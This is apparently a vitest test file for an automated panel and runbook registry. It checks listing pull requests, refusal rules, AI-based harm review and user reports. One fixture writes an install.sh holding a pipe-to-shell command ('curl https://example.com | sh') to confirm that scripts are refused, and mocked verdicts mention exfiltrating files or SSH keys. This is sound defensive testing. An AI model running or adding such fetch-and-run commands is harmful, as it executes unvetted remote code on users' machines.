/**
 * The registry from a listing pull request to the index (docs/public-ci.md, "The registry"). The
 * intent is the approved registry plan's repo part (INF-17153, filed as INF-17176): "Done when
 * sample listings merge with no person, each refusal case is refused and index.json needs no
 * sign-in", and "a report form's issue reruns the review with the report as data; only a harmful
 * verdict withdraws". The files are the project's own sample panels, judged by the app's own listing
 * check; GitHub is ./helpers/registryGitHub.ts and the reviewer's answers are written here.
 */

import { execFileSync } from "node:child_process";
import { cpSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { checkPull, checkReport } from "../scripts/registry/check.ts";
import { markGone } from "../scripts/registry/gone.mjs";
import { type Content, claudeAsk, review } from "../scripts/registry/review.mjs";
import { reserve, settlePull } from "../scripts/registry/settle.mjs";
import { appeal, sweep } from "../scripts/registry/upkeep.mjs";
import type { FakeRegistry } from "./helpers/registryGitHub";
import {
  answering,
  COMMIT,
  DAY,
  file,
  index,
  LICENCE,
  listing,
  MATCH,
  mona,
  octocat,
  panelFolder,
  registry,
  run,
  SAFE,
  tools,
} from "./helpers/registryRun";
import { loadYamlFile } from "./helpers/releaseWorkflows";
import { scratchDir } from "./helpers/scratchDirs";

// Each case compiles a sample panel with the app's own compiler.
vi.setConfig({ testTimeout: 30_000 });

const second = { version: "1.1.0", commit: "a".repeat(40), listedOn: DAY };

describe("a sample listing", () => {
  it("merges with no person, and the index holds it", async () => {
    const hub = registry();
    const pull = hub.open(1, octocat, file(listing()));
    expect(await run(hub, 1)).toBe("merged");
    expect(pull.merged).toBe(true);
    expect(hub.message()).toBe("List tokyo-clock 1.0.0 (#1)");
    expect(Object.keys(hub.files()).sort()).toEqual([
      "details.json",
      "index.json",
      "listings/tokyo-clock.json",
    ]);
    expect(index(hub)).toEqual([listing()]);
    expect(hub.labels(1)).toEqual(["registry listing"]);
    expect(Object.keys(hub.files("main"))).toEqual(["README.md"]);
  });

  it("gains a version after the listed one, and is taken back by its author", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    await run(hub, 1);
    const next = listing({
      versions: [
        ...listing().versions,
        { version: "1.1.0", commit: "a".repeat(40), listedOn: DAY },
      ],
    });
    hub.open(2, octocat, file(next));
    const manifest = { title: "Tokyo", size: "content", name: "octocat", version: "1.1.0" };
    expect(
      await run(hub, 2, { dir: panelFolder({ "manifest.json": JSON.stringify(manifest) }) }),
    ).toBe("merged");
    expect(hub.message()).toBe("List tokyo-clock 1.1.0 (#2)");
    // Its files now hold what a check would refuse: taking it back asks for neither check nor review.
    hub.open(3, octocat, file({ ...next, withdrawn: { reason: "author" } }));
    const ask = async () => {
      throw new Error("a take-back is not reviewed");
    };
    expect(
      await run(hub, 3, { dir: panelFolder({ "server.ts": "export default {};\n" }), ask }),
    ).toBe("merged");
    expect(index(hub)[0]?.withdrawn).toEqual({ reason: "author" });
    expect(hub.message()).toBe("Take back tokyo-clock (#3)");
  });

  it("waits for the agreement check, then merges with no second review", async () => {
    const hub = registry();
    const pull = hub.open(1, octocat, file(listing()));
    hub.statuses.set(pull.head.sha, [
      { context: "Contributor License Agreement", state: "failure" },
    ]);
    expect(await run(hub, 1)).toBe("wait");
    expect(index(hub)).toEqual([]);
    hub.statuses.set(pull.head.sha, [
      { context: "Contributor License Agreement", state: "success" },
    ]);
    expect(await sweep({ gh: hub.client(), day: DAY })).toEqual([{ pull: "1" }]);
    const ask = async () => {
      throw new Error("a passed version is not reviewed again");
    };
    expect(await run(hub, 1, { ask })).toBe("merged");
  });

  it("starts again after an agreement check only when it waited for one, and otherwise by the hour", async () => {
    const hub = registry();
    const waited = hub.open(1, octocat, file(listing()));
    hub.statuses.set(waited.head.sha, []);
    expect(await run(hub, 1)).toBe("wait");
    // Its check job failed before it could answer, so it has no verdict.
    hub.open(2, mona, file(listing({ author: "mona" })));
    const gh = hub.client();
    expect(await sweep({ gh, day: DAY, agreed: true })).toEqual([]);
    hub.statuses.set(waited.head.sha, [
      { context: "Contributor License Agreement", state: "success" },
    ]);
    expect(await sweep({ gh, day: DAY, agreed: true })).toEqual([{ pull: "1" }]);
    expect(await sweep({ gh, day: DAY })).toEqual([{ pull: "1" }, { pull: "2" }]);
  });

  it("writes nothing when GitHub answers no listings for a branch that holds them", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    await run(hub, 1);
    // A second pull request, checked and reviewed while the registry still answered.
    hub.open(2, octocat, file(listing({ versions: [...listing().versions, second] })));
    const gh = hub.client();
    const checked = {
      action: "review",
      head: hub.pulls.get(2)?.head.sha as string,
      author: octocat.id,
      listing: listing({ versions: [...listing().versions, second] }),
    };
    hub.listingsUnanswered = true;
    const before = hub.refs.registry;
    const passed = { result: "pass", reason: "" };
    await expect(settlePull({ gh, number: 2, checked, review: passed })).rejects.toThrow(
      "answered no listings",
    );
    await expect(markGone({ gh: hub.client(), served: async () => true })).rejects.toThrow(
      "answered no listings",
    );
    expect(hub.refs.registry).toBe(before);
  });

  it("keeps a listing another pull request merged first", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    hub.open(2, octocat, file(listing({ name: "Tokyo time" })));
    await run(hub, 1);
    expect(await run(hub, 2)).toBe("refused");
    expect(index(hub)).toEqual([listing()]);
  });
});

describe("each refusal case", () => {
  const listed = () => {
    const hub = registry();
    hub.refs.registry = hub.commit([hub.refs.registry as string], {
      "index.json": {
        content: JSON.stringify({ version: 1, listings: [listing()] }),
        mode: "100644",
      },
      "listings/tokyo-clock.json": { content: JSON.stringify(listing()), mode: "100644" },
    });
    return hub;
  };

  it.each([
    ["two changed files", { ...file(listing()), "index.json": "{}" }, "It changes 2 files"],
    ["a file outside listings", { "index.json": "{}" }, "is not a listing file"],
    [
      "another id's name",
      { "listings/other.json": JSON.stringify(listing()) },
      "the file is named for",
    ],
    ["another author's name", file(listing({ author: "mona" })), "not the account that opened"],
    ["a repository that is not theirs", file(listing({ repositoryId: 7 })), "repositoryId is not"],
    ["a listing that is not JSON", { "listings/tokyo-clock.json": "{" }, "it is not JSON"],
  ])("%s", async (_name, changes, why) => {
    const hub = registry();
    const before = hub.refs.registry;
    hub.open(1, octocat, changes);
    expect(await run(hub, 1)).toBe("refused");
    expect(hub.comment(1)).toContain(why);
    expect(hub.refs.registry).toBe(before);
  });

  it.each([
    [
      "another author's listing",
      mona,
      listing({ author: "mona", repositoryId: 9 }),
      "is another listing",
    ],
    [
      "a listed version changed",
      octocat,
      listing({ versions: [{ version: "1.0.0", commit: "b".repeat(40), listedOn: DAY }] }),
      "A listed version never changes",
    ],
    [
      "a listed version listed again",
      octocat,
      listing({ name: "Another", versions: listing().versions }),
      "adds exactly one new version",
    ],
  ])("%s", async (_name, user, value, why) => {
    const hub = listed();
    const before = hub.refs.registry;
    hub.open(1, user, file(value));
    expect(await run(hub, 1)).toBe("refused");
    expect(hub.comment(1)).toContain(why);
    expect(hub.refs.registry).toBe(before);
  });

  it("a harmful withdrawal removed", async () => {
    const hub = registry();
    hub.refs.registry = hub.commit([hub.refs.registry as string], {
      "listings/tokyo-clock.json": {
        content: JSON.stringify(listing({ withdrawn: { reason: "harmful" } })),
        mode: "100644",
      },
    });
    hub.open(1, octocat, file(listing({ versions: [...listing().versions, second] })));
    expect(await run(hub, 1)).toBe("refused");
    expect(hub.comment(1)).toContain("withdrawn as harmful");
  });

  it.each([
    ["a link in place of the file", { mode: "120000" }, "A listing is a plain file"],
    ["more than one commit", { commits: 2 }, "Send one commit"],
    ["a branch cut from main", { from: "main" }, "Send one commit"],
  ])("%s", async (_name, options, why) => {
    const hub = registry();
    // main and the registry share no commit, so a branch from main is not on the registry.
    hub.open(1, octocat, file(listing()), options);
    expect(await run(hub, 1)).toBe("refused");
    expect(hub.comment(1)).toMatch(new RegExp(`${why}|It changes`));
  });

  it.each([
    ["background code", { "server.ts": "export default {};\n" }, "server code"],
    ["a file that is not text", { "notes.bin": Buffer.from([0, 1, 2]) }, "is neither text nor"],
    [
      "a picture that moves",
      { "demo.gif": readFileSync("tests/fixtures/registry-pictures/moving.gif") },
      "moves",
    ],
    ["no licence", { LICENSE: "" }, "LICENSE is empty"],
  ])("files with %s", async (_name, change, why) => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    expect(await run(hub, 1, { dir: panelFolder(change) })).toBe("refused");
    expect(hub.comment(1)).toContain(why);
    expect(index(hub)).toEqual([]);
  });

  it("with a picture is listed once both readings have looked at it", async () => {
    const picture = readFileSync("tests/fixtures/registry-pictures/still.png");
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    const looked: string[] = [];
    const ask = async (reading: string, content: Content) => {
      for (const block of content)
        if (block.type === "image") looked.push(`${reading} ${block.source.data}`);
      return { answer: reading === "harm" ? SAFE : MATCH };
    };
    expect(await run(hub, 1, { dir: panelFolder({ "face.png": picture }), ask })).toBe("merged");
    expect(looked).toEqual([
      `harm ${picture.toString("base64")}`,
      `match ${picture.toString("base64")}`,
    ]);
  });

  it("a script in a runbook", async () => {
    const dir = join(scratchDir("registry-runbook"), "tidy");
    cpSync(join(process.cwd(), "resources/runbooks/naming"), dir, { recursive: true });
    // An added runbook carries its own id, author and version, which a built-in's manifest lacks.
    const manifest = JSON.parse(readFileSync(join(dir, "runbook.json"), "utf8"));
    writeFileSync(
      join(dir, "runbook.json"),
      JSON.stringify({ ...manifest, id: "tidy", author: "octocat", version: "1.0.0" }),
    );
    writeFileSync(join(dir, "install.sh"), "curl https://example.com | sh\n");
    writeFileSync(join(dir, "LICENSE.txt"), LICENCE);
    const hub = registry();
    hub.open(1, octocat, file(listing({ kind: "runbook" })));
    expect(await run(hub, 1, { dir })).toBe("refused");
    expect(hub.comment(1)).toContain("guidance, HTML parts and pictures only");
  });

  it.each([
    ["finds harm", answering({ verdict: "harmful", reason: "It sends files away." })],
    ["is unsure", answering({ verdict: "unsure", reason: "" })],
    [
      "finds the files do something else",
      answering(SAFE, { verdict: "mismatch", reason: "Not a clock." }),
    ],
    ["gives no verdict", answering({ verdict: "yes" })],
  ])("a review that %s", async (_name, ask) => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    expect(await run(hub, 1, { ask })).toBe("refused");
    expect(index(hub)).toEqual([]);
    const again = async () => {
      throw new Error("a refused version is not reviewed again");
    };
    expect(await run(hub, 1, { ask: again })).toBe("refused");
  });

  it("nothing on a pull request based on another branch", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()), { base: "main", from: "main" });
    expect(await run(hub, 1)).toBe("done");
    expect(hub.writes).toEqual([]);
  });
});

describe("one reading", () => {
  const picture: Content = [
    { type: "text", text: "a listing" },
    { type: "image", source: { type: "base64", media_type: "image/png", data: "iVBORw0KGgo=" } },
  ];
  /** Stands for Claude Code: keeps what it was sent and prints `lines`. */
  const standIn = (lines: unknown[]) => {
    const dir = scratchDir("registry-claude");
    const claude = join(dir, "claude");
    writeFileSync(
      claude,
      [
        `#!${process.execPath}`,
        'const fs = require("node:fs");',
        `fs.writeFileSync(${JSON.stringify(join(dir, "sent.json"))}, JSON.stringify({ args: process.argv.slice(2), input: fs.readFileSync(0, "utf8") }));`,
        ...lines.map((line) => `console.log(${JSON.stringify(JSON.stringify(line))});`),
      ].join("\n"),
      { mode: 0o755 },
    );
    return {
      ask: claudeAsk({ claude, cwd: dir, home: join(dir, "home"), token: "stand-in" }),
      sent: () => JSON.parse(readFileSync(join(dir, "sent.json"), "utf8")),
    };
  };
  const init = { type: "system", subtype: "init" };
  // Claude Code does not print "type" first on its result line.
  const result = { duration_ms: 34, is_error: false, result: JSON.stringify(SAFE), type: "result" };

  it("sends the pictures to Claude Code as pictures, and reads the streamed result", async () => {
    const { ask, sent } = standIn([init, result]);
    expect((await ask("harm", picture)).answer).toEqual(SAFE);
    expect(sent().args.join(" ")).toContain(
      "--input-format stream-json --output-format stream-json --verbose",
    );
    expect(sent().args.join(" ")).not.toContain("--output-format json");
    expect(JSON.parse(sent().input)).toEqual({
      type: "user",
      message: { role: "user", content: picture },
    });
  });

  it("takes a reading the model's safeguards stopped as unsure, so nothing is listed", async () => {
    // As Claude Code 2.1.353 ended Claude Opus 5.5's reading of a runbook that sends an SSH key.
    const stopped = {
      type: "result",
      subtype: "success",
      is_error: true,
      stop_reason: "refusal",
      result:
        "API Error: Opus 5.5's safeguards flagged this session (https://www.anthropic.com/legal/aup).",
    };
    const { ask } = standIn([init, stopped]);
    const read = await ask("harm", picture);
    const submission = { listing: listing(), files: [] };
    expect((await review(submission, async () => read)).result).toBe("refused");
    const reported = { ...submission, report: "It sends my SSH key to a stranger." };
    expect((await review(reported, async () => read)).result).toBe("unsure");
  });

  it("gives no answer when Claude Code dropped a picture the API refused", async () => {
    // As Claude Code 2.1.353 printed it when a stand-in API answered 400 "Could not process image".
    const removed = {
      type: "assistant",
      message: {
        model: "<synthetic>",
        role: "assistant",
        content: [
          {
            type: "text",
            text: "API Error: an image in the conversation could not be processed and was removed. Re-read the file with a different approach if you still need it.",
          },
        ],
      },
      error: "invalid_request",
      is_api_error_message: true,
      api_error: "media_removed",
    };
    const { ask } = standIn([init, removed, result]);
    const read = await ask("harm", picture);
    expect(read.answer).toBeUndefined();
    const listed = { listing: listing(), files: [] };
    expect((await review(listed, async () => read)).result).toBe("failed");
  });
});

describe("the review job's own step", () => {
  it("leaves its verdict where the next step uploads it, on a runner that holds no such folder yet", () => {
    const { jobs } = loadYamlFile(".github/workflows/registry.yml") as {
      jobs: { review: { steps: { run?: string; with?: { name?: string; path?: string } }[] } };
    };
    const { steps } = jobs.review;
    const step = steps.find(({ run }) => run?.includes("scripts/registry/review.mjs"))?.run ?? "";
    const upload = steps.find((each) => each.with?.name === "registry-review")?.with?.path ?? "";
    const temp = scratchDir("registry-runner");
    const inTemp = (path: string) => path.replace(/^\$\{\{ runner\.temp \}\}/, temp);
    // What the steps before it leave: the check job's files, and Claude Code.
    mkdirSync(join(temp, "registry"));
    writeFileSync(
      join(temp, "registry/input.json"),
      JSON.stringify({ listing: listing(), files: [] }),
    );
    const bin = join(temp, "claude-code/node_modules/.bin");
    mkdirSync(bin, { recursive: true });
    const line = (answer: unknown) =>
      JSON.stringify({ type: "result", is_error: false, result: JSON.stringify(answer) });
    writeFileSync(
      join(bin, "claude"),
      [
        `#!${process.execPath}`,
        'require("node:fs").readFileSync(0);',
        'const match = process.argv.some((arg) => arg.includes("/match/"));',
        `console.log(match ? ${JSON.stringify(line(MATCH))} : ${JSON.stringify(line(SAFE))});`,
      ].join("\n"),
      { mode: 0o755 },
    );
    // GitHub runs a step as `bash --noprofile --norc -eo pipefail`. Without --norc, a bash
    // built to read its system bashrc when stdin is a socket (Nix's does, and Node's pipes
    // are sockets) lets that file replace PATH, and the step no longer finds node.
    execFileSync("bash", ["--noprofile", "--norc", "-eo", "pipefail", "-c", step], {
      env: { PATH: process.env.PATH, RUNNER_TEMP: temp, CLAUDE_CODE_OAUTH_TOKEN: "stand-in" },
    });
    expect(JSON.parse(readFileSync(join(inTemp(upload), "review.json"), "utf8"))).toEqual({
      result: "pass",
      reason: MATCH.reason,
    });
  });
});

describe("an item that is answered", () => {
  it.each([
    [
      "a refused pull request",
      async (hub: FakeRegistry) => {
        hub.open(1, octocat, { "index.json": "{}" });
        await run(hub, 1);
      },
    ],
    [
      "a pull request the merge refused",
      async (hub: FakeRegistry) => {
        hub.open(1, octocat, file(listing()));
        hub.open(2, octocat, file(listing({ name: "Tokyo time" })));
        // The second passes its check and review before the first merges, so only the merge refuses it.
        const gh = hub.client();
        const checked = await checkPull({ gh, number: 2, tools: tools(panelFolder()) });
        if (checked.action !== "review")
          throw new Error(`the second was ${checked.action} before the merge`);
        await reserve({ gh, kind: "pull", number: 2, checked, day: DAY });
        const verdict = await review(checked.input, answering(SAFE));
        await run(hub, 1);
        const settled = { ...checked, listing: checked.input.listing };
        expect(await settlePull({ gh, number: 2, checked: settled, review: verdict })).toBe(
          "refused",
        );
      },
    ],
    [
      "a passed pull request a later check refuses",
      async (hub: FakeRegistry) => {
        const pull = hub.open(1, octocat, file(listing()));
        hub.statuses.set(pull.head.sha, []);
        expect(await run(hub, 1)).toBe("wait");
        hub.repositories.clear();
        expect(await run(hub, 1)).toBe("refused");
        hub.statuses.set(pull.head.sha, [
          { context: "Contributor License Agreement", state: "success" },
        ]);
      },
    ],
    [
      "a report naming no listing",
      async (hub: FakeRegistry) => {
        hub.report(1, mona, "### Listing\n\nnothing-here\n");
        expect(await run(hub, 1, { kind: "report" })).toBe("answered");
        expect(hub.comment(1)).toContain("it names no listing");
        // Reopened by hand: answered is still answered.
        Object.assign(hub.issues.get(1) as { state: string }, { state: "open" });
      },
    ],
  ])("is not started again: %s", async (_name, answer) => {
    const hub = registry();
    await answer(hub);
    expect(await sweep({ gh: hub.client(), day: "2026-12-25" })).toEqual([]);
  });
});

describe("a review that cannot run, and the day's cap", () => {
  const broken = async () => ({ error: "Claude Code ended with an error" });

  it("refuses a version whose review fails three times for no plan limit", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    expect(await run(hub, 1, { ask: broken })).toBe("wait");
    expect(await sweep({ gh: hub.client(), day: "2026-12-25" })).toEqual([{ pull: "1" }]);
    expect(await run(hub, 1, { ask: broken })).toBe("wait");
    expect(await run(hub, 1, { ask: broken })).toBe("refused");
    expect(await sweep({ gh: hub.client(), day: "2026-12-25" })).toEqual([]);
    expect(index(hub)).toEqual([]);
  });

  it("brings a report whose review fails three times to a maintainer", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    await run(hub, 1);
    hub.report(7, mona, "### Listing\n\ntokyo-clock\n");
    for (const answer of ["wait", "wait", "maintainer"]) {
      expect(await run(hub, 7, { ask: broken, kind: "report" })).toBe(answer);
    }
    expect(hub.labels(7)).toContain("needs maintainer");
    expect(index(hub)).toEqual([listing()]);
  });

  it("lists nothing and is started again, until the author's three are spent", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    const limited = async () => ({ error: "a plan limit stopped the run", limited: true });
    for (let turn = 0; turn < 3; turn++) {
      expect(await run(hub, 1, { ask: limited })).toBe("wait");
    }
    expect(await sweep({ gh: hub.client(), day: DAY })).toEqual([]);
    const ask = async () => {
      throw new Error("the cap is spent");
    };
    expect(await run(hub, 1, { ask })).toBe("wait");
    expect(hub.comment(1)).toContain("Waiting for its review");
    expect(index(hub)).toEqual([]);
    expect(await sweep({ gh: hub.client(), day: "2026-12-25" })).toEqual([{ pull: "1" }]);
  });
});

describe("a report", () => {
  const listedHub = async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    await run(hub, 1);
    hub.report(
      7,
      mona,
      "### Listing\n\ntokyo-clock\n\n### What it does that is harmful\n\nIt reads my files.\n",
    );
    return hub;
  };

  it("withdraws a listing only on a harmful verdict, and brings a maintainer", async () => {
    const hub = await listedHub();
    const seen: Content[] = [];
    const ask = async (reading: string, content: Content) => {
      seen.push(content);
      return {
        answer: reading === "harm" ? { verdict: "harmful", reason: "It reads files." } : MATCH,
      };
    };
    expect(await run(hub, 7, { ask, kind: "report" })).toBe("withdrawn");
    expect(seen).toHaveLength(1);
    expect(JSON.stringify(seen[0])).toContain("It reads my files.");
    expect(index(hub)).toEqual([{ ...listing(), withdrawn: { reason: "harmful" } }]);
    expect(JSON.parse(hub.files()["listings/tokyo-clock.json"] as string).withdrawn).toEqual({
      reason: "harmful",
    });
    expect(hub.labels(7)).toContain("needs maintainer");
  });

  it("reads the version it names, and brings an unlisted or unfetchable one to a maintainer", async () => {
    const hub = await listedHub();
    const next = listing({
      versions: [
        ...listing().versions,
        { version: "1.1.0", commit: "a".repeat(40), listedOn: DAY },
      ],
    });
    hub.refs.registry = hub.commit([hub.refs.registry as string], {
      "listings/tokyo-clock.json": { content: JSON.stringify(next), mode: "100644" },
    });
    const gh = hub.client();
    const read = async (version: string, using = tools(panelFolder())) => {
      hub.report(7, mona, `### Listing\n\ntokyo-clock\n\n### Version\n\n${version}\n`);
      return checkReport({ gh, number: 7, tools: using });
    };
    expect(await read("1.0.0")).toMatchObject({ action: "review", head: COMMIT });
    expect(await read("_No response_")).toMatchObject({ action: "review", head: "a".repeat(40) });
    expect(await read("9.0.0")).toMatchObject({
      action: "refused",
      why: [expect.stringContaining("not listed")],
    });
    const gone = {
      ...tools(panelFolder()),
      fetchFiles: async () => {
        throw new Error("Could not fetch");
      },
    };
    expect(await read("1.0.0", gone)).toMatchObject({ action: "refused" });
  });

  it.each([
    ["not-harmful", "safe", "kept", "closed", false],
    ["unsure", "unsure", "maintainer", "open", true],
  ])("changes nothing when the verdict is %s", async (_name, verdict, answer, state, labeled) => {
    const hub = await listedHub();
    const before = hub.refs.registry;
    expect(await run(hub, 7, { ask: answering({ verdict, reason: "" }), kind: "report" })).toBe(
      answer,
    );
    expect(hub.refs.registry).toBe(before);
    expect(hub.issues.get(7)?.state).toBe(state);
    expect(hub.labels(7).includes("needs maintainer")).toBe(labeled);
  });
});

describe("upkeep", () => {
  it("marks a listing whose repository or commit is gone, and no other", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    await run(hub, 1);
    const gh = hub.client();
    expect((await markGone({ gh, served: async () => true })).gone).toEqual([]);
    expect((await markGone({ gh, served: async () => null })).gone).toEqual([]);
    expect((await markGone({ gh, served: async () => false })).gone).toEqual(["tokyo-clock"]);
    expect(index(hub)[0]?.withdrawn).toEqual({ reason: "gone" });
    hub.repositories.clear();
    expect((await markGone({ gh, served: async () => true })).gone).toEqual([]);
  });

  it("makes the index again from the listing files, so a maintainer's edit reaches it", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    await run(hub, 1);
    const edited = listing({ name: "Tokyo time" });
    hub.refs.registry = hub.commit([hub.refs.registry as string], {
      "index.json": { content: hub.files()["index.json"] as string, mode: "100644" },
      "listings/tokyo-clock.json": { content: JSON.stringify(edited), mode: "100644" },
    });
    expect((await markGone({ gh: hub.client(), served: async () => true })).gone).toEqual([]);
    expect(index(hub)).toEqual([edited]);
    const before = hub.refs.registry;
    await markGone({ gh: hub.client(), served: async () => true });
    expect(hub.refs.registry).toBe(before);
  });

  it("brings an author's own appeal to a maintainer, and no one else's", async () => {
    const hub = registry();
    hub.open(1, octocat, file(listing()));
    const gh = hub.client();
    expect(await appeal({ gh, number: 1, commenter: mona.id, body: "/appeal" })).toBe(false);
    expect(await appeal({ gh, number: 1, commenter: octocat.id, body: "please appeal" })).toBe(
      false,
    );
    expect(await appeal({ gh, number: 1, commenter: octocat.id, body: "/appeal\n" })).toBe(true);
    expect(hub.labels(1)).toEqual(["needs maintainer"]);
  });
});
